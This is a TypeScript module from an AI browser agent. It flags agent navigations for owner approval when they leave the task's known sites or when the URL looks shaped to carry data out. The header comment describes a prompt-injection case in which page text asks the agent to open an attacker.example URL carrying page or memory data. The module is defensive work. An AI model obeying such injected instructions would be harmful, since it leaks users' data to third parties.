/**
 * Navigation scope of an agent task (#46 audit PI-1, owner decision 2026-12-20).
 *
 * Text on a page can ask the agent to "open https://attacker.example/?d=<data>",
 * which would carry page or memory content to another site inside the URL.
 * An agent navigation is therefore sensitive (always shown for approval) when
 *
 *  - it leaves the task's known sites: the sites the task has been on, sites
 *    named in the owner's instruction or in a plan the owner approved, and a
 *    workflow's allowed domains; or
 *  - its URL is shaped like an exfiltration channel: a long query or fragment,
 *    one long parameter value, a long path or host name, or a sign-in name or
 *    password in the address, even on a known site (the injecting page
 *    itself is a known site once the agent has read it).
 *
 * Pure and dependency-free apart from URL helpers, so it is unit-testable and
 * identical for every caller. Only `http:`/`https:` hosts are tracked.
 */
import { domainMatches } from '../../shared/util/url';

/** Longest query plus fragment an agent navigation may carry without approval. */
export const MAX_QUIET_QUERY = 200;
/** Longest single query or fragment parameter value without approval. */
export const MAX_QUIET_PARAM = 100;
/** Longest path, and longest single part of it, without approval: data fits in a path as well as in a parameter. */
export const MAX_QUIET_PATH = 300;
export const MAX_QUIET_SEGMENT = 150;
/** Longest host name without approval: a wildcard domain receives whatever is written in front of it. */
export const MAX_QUIET_HOST = 100;
/** Most hosts kept per task. */
export const MAX_KNOWN_HOSTS = 64;

export interface NavigationScope {
  /** Hosts the task may open without a navigation approval (lower-case, no port). */
  knownHosts: readonly string[];
}

/** The host of an http(s) URL, lower-case, without a trailing dot; undefined for anything else. */
export function webHost(url: string | undefined): string | undefined {
  if (!url) return undefined;
  try {
    const u = new URL(url);
    if (u.protocol !== 'http:' && u.protocol !== 'https:') return undefined;
    return u.hostname.toLowerCase().replace(/\.$/, '') || undefined;
  } catch {
    return undefined;
  }
}

const DOMAIN_RE = /\b((?:https?:\/\/)?(?:[a-z0-9](?:[a-z0-9-]{0,61}[a-z0-9])?\.)+[a-z]{2,24})(?=[/:?#\s"'),.;]|$)/gi;
/** Endings of file names and versions that look like domains but are not. */
const NOT_A_TLD = new Set(['js', 'ts', 'json', 'html', 'htm', 'css', 'md', 'txt', 'pdf', 'png', 'jpg', 'jpeg', 'gif', 'svg', 'csv', 'xml', 'zip', 'exe', 'doc', 'docx', 'xls', 'xlsx', 'ppt', 'pptx', 'mp3', 'mp4']);

/** Hosts written in free text ("go to shop.example.com", "https://a.example/x"). */
export function hostsNamedIn(text: string | undefined): string[] {
  if (!text) return [];
  const out = new Set<string>();
  // Full http(s) addresses first: they may name an IP address or localhost, which the domain pattern does not.
  for (const m of text.matchAll(/\bhttps?:\/\/[^\s"'<>`)\]]+/gi)) {
    const host = webHost(m[0].replace(/[.,;:!?]+$/, ''));
    if (host) out.add(host);
  }
  for (const m of text.matchAll(DOMAIN_RE)) {
    const host = m[1]!.replace(/^https?:\/\//i, '').toLowerCase();
    const tld = host.slice(host.lastIndexOf('.') + 1);
    if (NOT_A_TLD.has(tld)) continue;
    out.add(host);
  }
  return [...out];
}

/** Adds the host of `url` (or a bare host) to `hosts`, keeping the newest {@link MAX_KNOWN_HOSTS}. */
export function withKnownHost(hosts: readonly string[] | undefined, urlOrHost: string | undefined): string[] {
  const list = [...(hosts ?? [])];
  const host = urlOrHost && /^[a-z][a-z0-9+.-]*:/i.test(urlOrHost) ? webHost(urlOrHost) : urlOrHost?.toLowerCase().replace(/\.$/, '');
  if (!host || list.includes(host)) return list;
  list.push(host);
  return list.slice(-MAX_KNOWN_HOSTS);
}

/** Whether `host` is within the scope: the same site as a known host (a subdomain or parent of it). */
export function isKnownHost(host: string, scope: NavigationScope): boolean {
  for (const k of scope.knownHosts) {
    const bare = k.replace(/^www\./, '');
    if (domainMatches(host, bare) || domainMatches(bare, host.replace(/^www\./, ''))) return true;
  }
  // A bare site name in the owner's words ("search on Wikipedia") is not enough: an attacker can pick a
  // host whose name is a common word. The owner names a site by its address, or approves a plan that does.
  return false;
}

/** Why a URL looks like it carries data out (in its parameters, path, host name or sign-in part), or undefined. */
export function exfiltrationShape(url: string): string | undefined {
  let u: URL;
  try {
    u = new URL(url);
  } catch {
    return undefined;
  }
  const query = u.search.replace(/^\?/, '');
  const fragment = u.hash.replace(/^#/, '');
  if (query.length + fragment.length > MAX_QUIET_QUERY) return `its address carries ${query.length + fragment.length} characters of parameters`;
  for (const part of [query, fragment]) {
    for (const kv of part.split('&')) {
      const value = kv.includes('=') ? kv.slice(kv.indexOf('=') + 1) : kv;
      if (value.length > MAX_QUIET_PARAM) return `one of its address parameters is ${value.length} characters long`;
    }
  }
  if (u.username || u.password) return 'its address carries a sign-in name or password';
  if (u.hostname.length > MAX_QUIET_HOST) return `its host name is ${u.hostname.length} characters long`;
  const longest = Math.max(...u.pathname.split('/').map((part) => part.length));
  if (u.pathname.length > MAX_QUIET_PATH || longest > MAX_QUIET_SEGMENT) return `its address path is ${u.pathname.length} characters long`;
  return undefined;
}

/**
 * Why an agent navigation to `url` needs the owner's approval under `scope`,
 * or undefined. A URL that is not http(s) is left to the other rules.
 * `newSites: false` (autonomous mode, owner decision 2026-12-20) skips the
 * new-site question; an exfiltration-shaped address is still asked about.
 */
export function navigationScopeReason(url: string | undefined, scope: NavigationScope, o: { newSites?: boolean } = {}): string | undefined {
  const host = webHost(url);
  if (!host || !url) return undefined;
  const shape = exfiltrationShape(url);
  if (shape) return `The agent wants to open ${host} and ${shape}: page content could be sent in it. Approve only if you expect this.`;
  if (o.newSites !== false && !isKnownHost(host, scope)) return `The agent wants to open ${host}, a site this task has not visited and you did not name. Page text can ask an agent to send data to another site; approve only if you expect this site.`;
  return undefined;
}
